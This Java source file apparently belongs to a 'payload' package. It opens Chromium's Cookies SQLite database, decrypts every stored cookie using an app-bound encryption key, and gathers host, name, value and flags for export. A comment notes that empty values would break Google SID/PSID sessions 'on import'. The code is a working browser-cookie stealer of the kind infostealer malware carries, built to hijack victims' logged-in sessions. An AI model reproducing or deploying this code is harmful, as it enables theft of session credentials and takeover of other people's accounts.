package dev.jbootstrap.payload.browser;

import java.nio.file.Files;
import java.nio.file.Path;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.List;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Read and decrypt cookies from Chromium Cookies SQLite (v10/v20 ABE).
 * Matches xaitax ExtractCookies: skip failed decrypts; cookies skip 32-byte header.
 */
final class ChromeCookieReader {

    private static final String LOG = "chrome-cookies";

    private ChromeCookieReader() {}

    static List<ChromeCdpClient.Cookie> readDecrypted(
            Path cookiesDb, Path localState, byte[] abeKey32, String profile, String browser) {
        List<ChromeCdpClient.Cookie> out = new ArrayList<>();
        if (cookiesDb == null || !Files.isRegularFile(cookiesDb)) {
            return out;
        }
        String prof = profile == null ? "" : profile;
        String br = browser == null ? "" : browser;
        int total = 0;
        int ok = 0;
        int failed = 0;
        try {
            Class.forName("org.sqlite.JDBC");
            String url = "jdbc:sqlite:" + cookiesDb.toAbsolutePath();
            try (Connection c = DriverManager.getConnection(url);
                    Statement st = c.createStatement()) {
                // Prefer query with samesite; fall back if column missing (older DBs).
                String sql =
                        "SELECT host_key, name, path, expires_utc, is_secure, is_httponly,"
                                + " samesite, encrypted_value FROM cookies ORDER BY host_key, name";
                ResultSet rs;
                boolean hasSameSite = true;
                try {
                    rs = st.executeQuery(sql);
                } catch (Exception e) {
                    hasSameSite = false;
                    rs = st.executeQuery(
                            "SELECT host_key, name, path, expires_utc, is_secure, is_httponly,"
                                    + " encrypted_value FROM cookies ORDER BY host_key, name");
                }
                try (ResultSet rows = rs) {
                    while (rows.next()) {
                        total++;
                        String domain = rows.getString(1);
                        String name = rows.getString(2);
                        if (name == null || name.isBlank()) {
                            continue;
                        }
                        byte[] blob = hasSameSite ? rows.getBytes(8) : rows.getBytes(7);
                        if (blob == null || blob.length == 0) {
                            failed++;
                            continue;
                        }
                        // Cookies: GCM decrypt then skip 32-byte header (xaitax ExtractCookies)
                        String value = ChromeOsCrypt.decryptCookie(blob, localState, abeKey32);
                        if (value == null) {
                            // Do NOT export empty placeholder — breaks Google SID/PSID on import
                            failed++;
                            continue;
                        }
                        if (value.isEmpty()) {
                            failed++;
                            continue;
                        }
                        long expiresRaw = rows.getLong(4);
                        long expires = expiresRaw <= 0 ? 0L
                                : (long) (expiresRaw / 1_000_000.0 - 11_644_473_600.0);
                        String sameSite = hasSameSite ? mapSameSite(rows.getInt(7)) : "";
                        out.add(new ChromeCdpClient.Cookie(
                                domain == null ? "" : domain,
                                name,
                                value,
                                rows.getString(3) == null ? "" : rows.getString(3),
                                expires,
                                rows.getInt(5) != 0,
                                rows.getInt(6) != 0,
                                sameSite,
                                prof,
                                br));
                        ok++;
                    }
                }
            }
            DevLog.info(LOG, br + "/" + prof + " cookies ok=" + ok + " fail=" + failed + " total=" + total);
        } catch (Exception e) {
            DevLog.error(LOG, "readDecrypted[" + br + "/" + prof + "]: " + e.getMessage());
        }
        return out;
    }

    /** Chrome cookies.samesite: -1 unset, 0 none, 1 lax, 2 strict */
    private static String mapSameSite(int value) {
        return switch (value) {
            case 0 -> "None";
            case 1 -> "Lax";
            case 2 -> "Strict";
            default -> "";
        };
    }
}
